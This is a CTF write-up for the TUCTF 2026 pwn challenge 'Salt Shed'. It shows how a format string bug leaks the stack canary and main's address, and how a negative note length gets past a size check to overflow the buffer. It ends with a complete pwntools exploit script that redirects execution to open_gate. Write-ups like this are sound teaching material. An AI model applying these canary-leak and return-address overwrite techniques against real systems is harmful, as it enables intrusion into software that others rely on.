---
title: "Salt Shed"
author: "Calvin Hall"
date: 2026-12-06
categories: ["PWN", "TUCTF 2026"]
tags: ["Buffer overflow", "Format string"]
partial_solve: false
used_ai: false
---

# Salt Shed
## Manual Inspection
We are provided the binary for this challenge, also contained here as salt_shed.  
Taking a look, I'm able to add orders for salt , providing the truck's name, and I am able to add notes to the orders, specifying their length. After doing so, I'm also able to view the existing orders' truck names and notes:

![Demonstration of the described functionality](../../assets/2026/SaltShed/SaltShedTest.png)

Since the user inputs (the truck name and the note) are printed out again, I check for a format string vulnerability:

![There is a format string vulnerability for the truck name](../../assets/2026/SaltShed/SaltShedFormat.png)

From these results, it's clear that there is a format string vulnerability for the truck name, but not the note that we can attach to it.  
Knowing this, I created a python script to leak the first 50 stack addresses, included here as leakstack.py. This is what it outputs:

![](../../assets/2026/SaltShed/SaltShedStack.png)

This is useful, but we still need a way to exploit it.  
Trying to set a note length above 64 leads to this message:

![Notes are 64 characters at most](../../assets/2026/SaltShed/SaltShedLimit.png)

This implies that the buffer for storing a note is only 64 bytes long.  
However, entering a negative number is allowed, and lets me write as many characters as I want:

![](../../assets/2026/SaltShed/SaltShedNegative.png)

This is likely because the comparison -1 < 64 is made, which is of course true, and that -1 is reinterpreted as a very large positive number rather than a negative number in two's complement when the note is read into the buffer, meaning that very long strings can be read into the buffer.  
To demonstrate that there is a buffer overflow here, writing 128 of the letter A into the buffer causes a stack smashing error:

![](../../assets/2026/SaltShed/SaltShedStackSmashing.png)

Now that I have a buffer overflow that I can use in combination with the info I've leaked from the stack, I need to figure out what I'm going to do with it.

## Static Analysis

Using ghidra, I decompiled the binary to take a look.  
The most interesting thing here is finding our target function, open_gate:

![](../../assets/2026/SaltShed/SaltShedOpenGate.png)

This reads the flag from an environment variable and prints it out, or, if the environment variable is not set, it prints (ask an admin).  
There was nothing of note here that I hadn't already discovered.

## Exploitation

Using leakstack.py, and checking what works and what doesn't, I found that stack index 31 contains the canary, and stack index 13 contains the address of main.  
Using these, I can exploit the buffer overflow to overwrite the return address with the address of open_gate.  
The full script is below, and also included here as exploit.py:  
```
from pwn import *

context.binary = elf = ELF("./salt_shed")
p = process("./salt_shed")

#gdb.attach(p, gdbscript="c")

# get canary at position 31 on the stack
p.recv()
p.sendline(b"1")
p.recv()
p.sendline(b"%31$p")
p.recv()
p.sendline(b"2")
canary = p.recv().split(b"\n")[1].split(b" ")[3].decode()
log.info(f"Found canary {canary}")

# get address of open_gate
p.sendline(b"1")
p.recv()
p.sendline(b"%13$p")
p.recv()
p.sendline(b"2")
leakedmain = p.recv().split(b"\n")[2].split(b" ")[3].decode()
log.info(f"Leaked main: {leakedmain}")

open_gate = int(leakedmain, 16) + elf.symbols["open_gate"] - elf.symbols["main"]
log.info(f"Address for open_gate is {hex(open_gate)}")

# craft and send payload
payload = b"A"*72 + p64(int(canary,16)) + b"A"*24 + p64(open_gate)
log.info(f"Payload is {payload}")

p.sendline(b"3")
p.recv()
p.sendline(b"0")
p.recv()
p.sendline(b"-1")
p.recv()
p.sendline(payload)
log.success(p.recv().decode())

p.close()
```

Running it shows that the open_gate function was reached, and that the flag would be printed out, if this were running on their server rather than a local copy:

![](../../assets/2026/SaltShed/SaltShedFlag.png)
